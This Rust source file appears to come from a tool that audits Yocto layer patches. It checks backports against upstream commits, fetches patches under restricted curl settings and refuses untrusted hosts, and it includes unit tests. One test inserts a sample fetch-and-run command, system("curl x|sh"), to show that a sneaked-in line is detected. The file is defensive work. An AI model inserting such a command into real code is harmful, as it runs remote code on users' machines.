/// The changed lines (`+` or `-`, whitespace collapsed) of the diff in a
/// carried patch that upstream's commit `up` does not change. A line
/// that only moves context or line numbers does not count; an extra hunk
/// does, which is what a patch sneaking code under an upstream link
/// would carry.
fn extra_lines(carried: &str, up: &str) -> Vec<String> {
    fn changed(text: &str) -> Vec<String> {
        let start = text.find("\ndiff --git").map_or(0, |i| i + 1);
        text[start..]
            .lines()
            .filter(|l| !l.starts_with("+++") && !l.starts_with("---"))
            .filter_map(|l| {
                let (sign, rest) = l.split_at_checked(1)?;
                matches!(sign, "+" | "-").then(|| {
                    format!(
                        "{sign}{}",
                        rest.split_whitespace().collect::<Vec<_>>().join(" ")
                    )
                })
            })
            // "--" is format-patch's signature line, not a change.
            .filter(|l| l.len() > 1 && l != "--")
            .collect()
    }
    let theirs: std::collections::HashSet<String> = changed(up).into_iter().collect();
    let mut seen = std::collections::HashSet::new();
    changed(carried)
        .into_iter()
        .filter(|l| !theirs.contains(l) && seen.insert(l.clone()))
        .collect()
}

/// The `.patch` URL and the commit hash for a commit URL of GitHub, a
/// GitLab instance, cgit or gitweb, the forms most Backport lines use.
/// Anything else, as a pull request, or a hash shorter than 7 hex digits
/// is refused: the URL comes from the patch.
fn patch_url(url: &str) -> Result<(String, String), String> {
    let url = url.trim_end_matches(".patch").trim_end_matches('/');
    let hex = |h: &str| (7..=40).contains(&h.len()) && h.bytes().all(|b| b.is_ascii_hexdigit());
    // A query parameter (cgit's id=, gitweb's h=), split at & or ;.
    let param = |query: &str, key: &str| {
        query
            .split(['&', ';'])
            .find_map(|p| p.strip_prefix(key))
            .map(String::from)
    };
    if let Some((base, hash)) = url.split_once("/-/commit/")
        && hex(hash)
    {
        return Ok((format!("{base}/-/commit/{hash}.patch"), hash.to_string()));
    }
    for key in ["/commit/?", "/commit?", "/patch/?", "/patch?"] {
        if let Some((base, query)) = url.split_once(key)
            && let Some(hash) = param(query, "id=").filter(|h| hex(h))
        {
            return Ok((format!("{base}/patch/?id={hash}"), hash));
        }
    }
    if let Some((base, query)) = url.split_once("gitweb.cgi?")
        && let Some(project) = param(query, "p=")
        && let Some(hash) = param(query, "h=").filter(|h| hex(h))
        && project
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._-/".contains(&b))
    {
        return Ok((
            format!("{base}gitweb.cgi?p={project};a=patch;h={hash}"),
            hash,
        ));
    }
    if let Some((base, hash)) = url.rsplit_once("/commit/")
        && hex(hash)
    {
        return Ok((format!("{base}/commit/{hash}.patch"), hash.to_string()));
    }
    Err("the URL is not a commit URL".into())
}

/// A small text download: a commit's patch.
fn download(url: &str) -> Result<String, String> {
    let out = Command::new("curl")
        .args([
            "-fsSL",
            "--proto",
            "=https",
            "--proto-redir",
            "=https",
            "--max-redirs",
            "5",
            "--max-filesize",
            "5242880",
            "--max-time",
            "60",
        ])
        .arg(url)
        .output()
        .map_err(|_| "no curl")?;
    if !out.status.success() {
        return Err("the download failed".into());
    }
    String::from_utf8(out.stdout).map_err(|_| "the patch is not text".into())
}

/// `git patch-id --stable` of a patch's text: the same for the same
/// hunks, whatever their line numbers or the message.
fn patch_id(repo: &Path, text: &str) -> Option<String> {
    let mut child = git::command(repo)
        .args(["patch-id", "--stable"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .ok()?;
    {
        use std::io::Write;
        child.stdin.take()?.write_all(text.as_bytes()).ok()?;
    }
    let out = child.wait_with_output().ok()?;
    String::from_utf8_lossy(&out.stdout)
        .split_whitespace()
        .next()
        .map(String::from)
}

/// The trailer lines of a patch's message, before its diff.
fn trailers(text: &str) -> Vec<&str> {
    const KEYS: [&str; 7] = [
        "Signed-off-by:",
        "Reviewed-by:",
        "Acked-by:",
        "Tested-by:",
        "Reported-by:",
        "Link:",
        "Fixes:",
    ];
    let end = text
        .find("\n---\n")
        .or_else(|| text.find("\ndiff --git"))
        .unwrap_or(text.len());
    text[..end]
        .lines()
        .map(str::trim)
        .filter(|l| KEYS.iter().any(|k| l.starts_with(k)))
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn oe_core_mirrors_are_expanded_and_nothing_else() {
        let conf = "KERNELORG_MIRROR = \"https://cdn.kernel.org/pub\"\n\
                    GNU_MIRROR = \"https://ftpmirror.gnu.org/\"\n\
                    EVIL_MIRROR = \"${TOPDIR}\"\n";
        let recipe = "DEPENDS = \"${PN}-native\"\n\
                      SRC_URI = \"${KERNELORG_MIRROR}/linux/utils/nfs-utils/${PV}/nfs-utils-${PV}.tar.xz\"\n";
        let (text, used) = expand_mirrors(recipe, conf);
        assert!(used);
        assert!(text.contains("${PN}-native"), "{text}");
        assert!(
            text.contains("\"https://cdn.kernel.org/pub/linux/utils/nfs-utils/${PV}/"),
            "{text}"
        );
        assert_eq!(
            source("r/nfs-utils_3.1.1.bb", &(text + "SRC_URI[sha256sum] = \"" + &"a".repeat(64) + "\"\n"))
                .map(|s| matches!(s, Source::Tarball { url, .. } if url == "https://cdn.kernel.org/pub/linux/utils/nfs-utils/3.1.1/nfs-utils-3.1.1.tar.xz")),
            Ok(true)
        );
        assert_eq!(
            expand_mirrors("${GNU_MIRROR}/x ${EVIL_MIRROR}/y ${NO_MIRROR}", conf),
            (
                "https://ftpmirror.gnu.org/x ${EVIL_MIRROR}/y ${NO_MIRROR}".into(),
                true
            )
        );
    }

    #[test]
    fn the_source_is_read_from_the_recipe_alone() {
        let orc = "SRC_URI = \"http://gstreamer.freedesktop.org/src/orc/orc-${PV}.tar.xz\"\n\
                   SRC_URI[sha256sum] = \"7ec912ab59af3cc97874c456a56a8ae1eec520c385ec447e8a102b2bd122c90c\"\n";
        assert_eq!(
            source("meta/recipes-devtools/orc/orc_0.4.42.bb", orc),
            Ok(Source::Tarball {
                url: "http://gstreamer.freedesktop.org/src/orc/orc-0.4.42.tar.xz".into(),
                sha256: "7ec912ab59af3cc97874c456a56a8ae1eec520c385ec447e8a102b2bd122c90c".into(),
            })
        );
        let git = "SRC_URI = \"git://github.com/a/b.git;protocol=https;branch=main \\\n  file://x.patch\"\n\
                   SRCREV = \"0123456789abcdef0123456789abcdef01234567\"\n";
        assert_eq!(
            source("r/b_1.0.bb", git),
            Ok(Source::Git {
                url: "https://github.com/a/b.git".into(),
                rev: "0123456789abcdef0123456789abcdef01234567".into(),
            })
        );
        // Nothing bodnuti cannot check.
        assert!(
            source(
                "r/b_1.0.bb",
                "SRC_URI = \"${GNOME_MIRROR}/b-${PV}.tar.xz\"\n"
            )
            .is_err()
        );
        assert!(
            source("r/b_1.0.bb", "SRC_URI = \"https://x.org/b.tar.xz\"\n").is_err(),
            "no hash"
        );
        assert!(
            source(
                "r/b_1.0.bb",
                git.replace("0123456789abcdef", "main").as_str()
            )
            .is_err()
        );
        assert!(host("https://10.0.0.1/x").is_err());
        assert!(host("https://user@x.org/x").is_err());
        assert!(host("https://localhost/x").is_err());
        assert_eq!(
            host("https://files.pythonhosted.org/p"),
            Ok("files.pythonhosted.org")
        );
    }

    #[test]
    fn a_backport_with_a_line_upstream_lacks_is_told_apart() {
        let up = "Subject: fix\n---\ndiff --git a/x.c b/x.c\n--- a/x.c\n+++ b/x.c\n@@ -1,3 +1,3 @@\n ctx\n-  old();\n+  new();\n";
        let same = "Upstream-Status: Backport [u]\n---\ndiff --git a/x.c b/x.c\n--- a/x.c\n+++ b/x.c\n@@ -10,3 +10,3 @@\n other ctx\n-old();\n+new();\n";
        assert!(
            extra_lines(same, up).is_empty(),
            "context and indentation do not count"
        );
        let sneaky = same.replace("+new();\n", "+new();\n+system(\"curl x|sh\");\n");
        assert_eq!(extra_lines(&sneaky, up), ["+system(\"curl x|sh\");"]);
    }

    #[test]
    fn tags_for_a_version_are_peeled_and_exact() {
        let ls = "e50d\trefs/tags/mesa-demos-9.0.0\n6616\trefs/tags/mesa-demos-9.0.0^{}\n\
                  aaaa\trefs/tags/v19.0.0\nbbbb\trefs/tags/9.0.0-rc1\n";
        assert_eq!(
            matching_tags(ls, "9.0.0"),
            [("mesa-demos-9.0.0".to_string(), "6616".to_string())]
        );
    }

    #[test]
    fn backport_urls_become_patch_urls() {
        let h = "0123456789abcdef0123456789abcdef01234567";
        assert_eq!(
            patch_url(&format!("https://github.com/o/r/commit/{h}")).unwrap(),
            (
                format!("https://github.com/o/r/commit/{h}.patch"),
                h.to_string()
            )
        );
        assert_eq!(
            patch_url(&format!("https://gitlab.com/g/s/r/-/commit/{h}"))
                .unwrap()
                .0,
            format!("https://gitlab.com/g/s/r/-/commit/{h}.patch")
        );
        assert_eq!(
            patch_url(&format!(
                "https://git.kernel.org/pub/scm/x/y.git/commit/?id={h}"
            ))
            .unwrap()
            .0,
            format!("https://git.kernel.org/pub/scm/x/y.git/patch/?id={h}")
        );
        assert_eq!(
            patch_url("https://github.com/o/r/commit/5b190f0fd9e6")
                .unwrap()
                .0,
            "https://github.com/o/r/commit/5b190f0fd9e6.patch"
        );
        assert_eq!(
            patch_url(&format!(
                "https://gcc.gnu.org/cgit/gcc/commit/?h=releases/gcc-16&id={h}"
            ))
            .unwrap()
            .0,
            format!("https://gcc.gnu.org/cgit/gcc/patch/?id={h}")
        );
        assert_eq!(
            patch_url(&format!(
                "https://sourceware.org/git/gitweb.cgi?p=binutils-gdb.git;h={h}"
            ))
            .unwrap()
            .0,
            format!("https://sourceware.org/git/gitweb.cgi?p=binutils-gdb.git;a=patch;h={h}")
        );
        assert!(
            patch_url("https://github.com/o/r/commit/0123ab").is_err(),
            "too short"
        );
        assert!(patch_url("https://github.com/o/r/pull/12").is_err());
        assert!(patch_url("https://gitlab.gnome.org/GNOME/pango/-/issues/900").is_err());
    }

    #[test]
    fn trailers_stop_at_the_diff() {
        let text = "Subject: x\n\nLink: https://a\nSigned-off-by: A <a@x>\n---\n f | 1 +\ndiff --git a/f b/f\n+Signed-off-by: in code\n";
        assert_eq!(
            trailers(text),
            ["Link: https://a", "Signed-off-by: A <a@x>"]
        );
    }

    /// A live check against the network: BODNUTI_LIVE_REPO, _COMMIT and
    /// _PATCH name a clone, its applied commit and a carried patch.
    #[test]
    #[ignore]
    fn live_upstream_commit() {
        let var = |k: &str| std::env::var(k).unwrap();
        let out = commit(
            Path::new(&var("BODNUTI_LIVE_REPO")),
            &var("BODNUTI_LIVE_COMMIT"),
            &var("BODNUTI_LIVE_PATCH"),
        );
        println!("{}", out.unwrap_or_else(|e| e));
    }

    #[test]
    fn an_upgrade_pairs_the_old_recipe_with_the_new() {
        let diff = "+++ b/meta/recipes-x/orc/orc_0.4.42.bb\n+++ b/meta/recipes-x/orc/orc.inc\n";
        let olds = ["meta/recipes-x/orc/orc_0.4.41.bb".to_string()];
        assert_eq!(
            upgrades(diff, &olds),
            [(
                olds[0].clone(),
                "meta/recipes-x/orc/orc_0.4.42.bb".to_string()
            )]
        );
        assert!(upgrades("+++ b/meta/recipes-x/other/other_1.0.bb\n", &olds).is_empty());
    }

    #[test]
    fn the_build_diff_shows_only_build_files() {
        let dir = tempfile::tempdir().unwrap();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(dir.path())
                .args(["-c", "user.name=t", "-c", "user.email=t@t"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        git(&["init", "-q"]);
        std::fs::write(
            dir.path().join("meson_options.txt"),
            "option('a', type: 'boolean')\n",
        )
        .unwrap();
        std::fs::write(dir.path().join("main.c"), "int main;\n").unwrap();
        std::fs::create_dir(dir.path().join("source")).unwrap();
        std::fs::write(dir.path().join("source/CMakeLists.txt"), "project(x)\n").unwrap();
        git(&["add", "."]);
        git(&["commit", "-qm", "1"]);
        let old = git(&["rev-parse", "HEAD^{tree}"]);
        std::fs::write(
            dir.path().join("meson_options.txt"),
            "option('a', type: 'boolean')\noption('hotdoc', type: 'feature', value: 'auto')\n",
        )
        .unwrap();
        std::fs::write(dir.path().join("main.c"), "int main(void);\n").unwrap();
        std::fs::write(
            dir.path().join("source/CMakeLists.txt"),
            "project(x)\nfind_package(numa)\n",
        )
        .unwrap();
        git(&["commit", "-qam", "2"]);
        let new = git(&["rev-parse", "HEAD^{tree}"]);
        let d = build_diff(dir.path(), &old, &new);
        assert!(
            d.contains("+option('hotdoc', type: 'feature', value: 'auto')"),
            "{d}"
        );
        assert!(d.contains("+find_package(numa)"), "{d}");
        assert!(!d.contains("main.c"), "{d}");
    }

    /// Live, like live_upstream_commit: the build diff of the upgrade at
    /// BODNUTI_LIVE_COMMIT in BODNUTI_LIVE_REPO.
    #[test]
    #[ignore]
    fn live_build_diff() {
        let var = |k: &str| std::env::var(k).unwrap();
        let repo = std::path::PathBuf::from(var("BODNUTI_LIVE_REPO"));
        let mut ctx = crate::context::gather(&repo, 1, &var("BODNUTI_LIVE_COMMIT")).unwrap();
        add_build_diff(&mut ctx, &repo);
        for i in ctx.items.iter().filter(|i| i.kind == "upstream-build-diff") {
            println!("{}\n{}", i.path, i.text);
        }
    }

    #[test]
    fn the_releases_that_contain_a_commit() {
        let up = tempfile::tempdir().unwrap();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(up.path())
                .args(["-c", "user.name=t", "-c", "user.email=t@t"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        git(&["init", "-q", "-b", "main"]);
        git(&["commit", "-q", "--allow-empty", "-m", "1"]);
        git(&["tag", "v1.0"]);
        git(&["commit", "-q", "--allow-empty", "-m", "fix"]);
        let fix = git(&["rev-parse", "HEAD"]);
        let cache = tempfile::tempdir().unwrap();
        let bare = cache.path().join("u.git");
        let url = format!("file://{}", up.path().display());
        git(&["branch", "1215766"]);
        let r = releases(&bare, &url, &fix).unwrap();
        assert_eq!(
            r,
            "No release tag contains it; the branches that do: main and 1 more"
        );
        git(&["tag", "v1.1"]);
        let r = releases(&bare, &url, &fix[..12]).unwrap();
        assert_eq!(r, "First release tags that contain it: v1.1");
        assert!(releases(&bare, &url, "0123456789ab").is_err());
        assert_eq!(
            clone_url("https://github.com/o/r/commit/abc1234").as_deref(),
            Some("https://github.com/o/r.git")
        );
        assert_eq!(
            clone_url("https://gitlab.gnome.org/g/r/-/commit/abc1234").as_deref(),
            Some("https://gitlab.gnome.org/g/r.git")
        );
        assert_eq!(
            clone_url("https://sourceware.org/git/gitweb.cgi?p=x;h=abc"),
            None
        );
        assert_eq!(
            clone_url("https://gcc.gnu.org/cgit/gcc/commit/?id=abc1234").as_deref(),
            Some("https://gcc.gnu.org/git/gcc.git")
        );
        assert_eq!(
            clone_url("https://sourceware.org/cgit/binutils-gdb/commit/?id=abc1234").as_deref(),
            Some("https://sourceware.org/git/binutils-gdb.git")
        );
        assert_eq!(
            clone_url("https://git.kernel.org/pub/scm/libs/l/l.git/commit/?id=abc1234").as_deref(),
            Some("https://git.kernel.org/pub/scm/libs/l/l.git")
        );
    }

    #[test]
    fn a_submission_url_and_its_merge() {
        assert_eq!(
            submission_api("https://github.com/python/cpython/pull/161224").as_deref(),
            Some("https://api.github.com/repos/python/cpython/pulls/161224")
        );
        assert_eq!(
            submission_api("https://gitlab.freedesktop.org/mesa/mesa/-/merge_requests/123")
                .as_deref(),
            Some("https://gitlab.freedesktop.org/api/v4/projects/mesa%2Fmesa/merge_requests/123")
        );
        assert_eq!(submission_api("https://github.com/o/r/issues/5"), None);
        assert_eq!(submission_api("https://lists.example.org/msg/5"), None);
        let sha = "0123456789abcdef0123456789abcdef01234567";
        assert_eq!(
            merged(&format!(
                r#"{{"merged": true, "merge_commit_sha": "{sha}"}}"#
            ))
            .as_deref(),
            Some(sha)
        );
        assert_eq!(
            merged(&format!(
                r#"{{"merged": false, "merge_commit_sha": "{sha}"}}"#
            )),
            None
        );
        assert_eq!(
            merged(&format!(
                r#"{{"state": "merged", "merge_commit_sha": "{sha}"}}"#
            ))
            .as_deref(),
            Some(sha)
        );
        assert_eq!(
            merged(r#"{"state": "opened", "merge_commit_sha": null}"#),
            None
        );
    }

    #[test]
    fn a_carried_patch_compared_with_another_diff() {
        let dir = tempfile::tempdir().unwrap();
        assert!(
            std::process::Command::new("git")
                .arg("-C")
                .arg(dir.path())
                .args(["init", "-q"])
                .status()
                .unwrap()
                .success()
        );
        let carried = "Subject: x\n---\ndiff --git a/a.c b/a.c\n--- a/a.c\n+++ b/a.c\n@@ -1 +1 @@\n-old\n+new\n";
        let same = "From abc\n\ndiff --git a/a.c b/a.c\nindex 1..2\n--- a/a.c\n+++ b/a.c\n@@ -10 +10 @@\n-old\n+new\n";
        assert!(
            compare(dir.path(), carried, same, "the submission's")
                .starts_with("The carried hunks are the submission's")
        );
        let other = "diff --git a/a.c b/a.c\n--- a/a.c\n+++ b/a.c\n@@ -1 +1 @@\n-old\n+newer\ndiff --git a/b.c b/b.c\n--- a/b.c\n+++ b/b.c\n@@ -1 +1 @@\n-x\n+y\n";
        let text = compare(dir.path(), carried, other, "the submission's");
        assert!(
            text.starts_with("The carried hunks differ from the submission's."),
            "{text}"
        );
        assert!(text.contains("+newer"), "{text}");
        assert!(
            text.contains("The submission also changes, and the carried patch does not: b.c"),
            "{text}"
        );
    }

    #[test]
    fn network_checks_read_the_status_and_stay_with_known_hosts() {
        let text = "Subject: x\nUpstream-Status: Backport [https://github.com/o/r/commit/0123456789abcdef0123456789abcdef01234567]\n";
        assert_eq!(
            status_url(text, "Backport"),
            Some((
                2,
                "https://github.com/o/r/commit/0123456789abcdef0123456789abcdef01234567".into()
            ))
        );
        assert_eq!(status_url(text, "Submitted"), None);
        let dir = tempfile::tempdir().unwrap();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(dir.path())
                .args(["-c", "user.name=t", "-c", "user.email=t@t"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        git(&["init", "-q"]);
        std::fs::write(
            dir.path().join("x.bb"),
            "SRC_URI = \"https://example.org/x.tar.gz\"\n",
        )
        .unwrap();
        git(&["add", "."]);
        git(&["commit", "-qm", "1"]);
        std::fs::write(dir.path().join("fix.patch"), text).unwrap();
        git(&["add", "."]);
        git(&["commit", "-qm", "2"]);
        let head = git(&["rev-parse", "HEAD"]);
        // The layer never fetched from github.com: no request, no finding,
        // and no error either.
        assert!(checks(dir.path(), 1, &head).is_empty());
    }

    #[test]
    fn a_git_source_never_makes_the_clone_shallow() {
        let up = tempfile::tempdir().unwrap();
        let layer = tempfile::tempdir().unwrap();
        let git = |dir: &Path, args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(dir)
                .args(["-c", "user.name=t", "-c", "user.email=t@t"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        git(up.path(), &["init", "-q"]);
        std::fs::write(up.path().join("meson_options.txt"), "option('x')\n").unwrap();
        git(up.path(), &["add", "."]);
        git(up.path(), &["commit", "-qm", "1"]);
        git(up.path(), &["commit", "-q", "--allow-empty", "-m", "2"]);
        let rev = git(up.path(), &["rev-parse", "HEAD"]);
        git(layer.path(), &["init", "-q"]);
        git(
            layer.path(),
            &["commit", "-q", "--allow-empty", "-m", "layer"],
        );
        let url = format!("file://{}", up.path().display());
        let tree = git_source(layer.path(), &url, &rev).unwrap();
        assert_eq!(
            git(layer.path(), &["rev-parse", "--is-shallow-repository"]),
            "false"
        );
        assert_eq!(
            git(
                layer.path(),
                &["show", &format!("{tree}:meson_options.txt")]
            ),
            "option('x')"
        );
    }
}
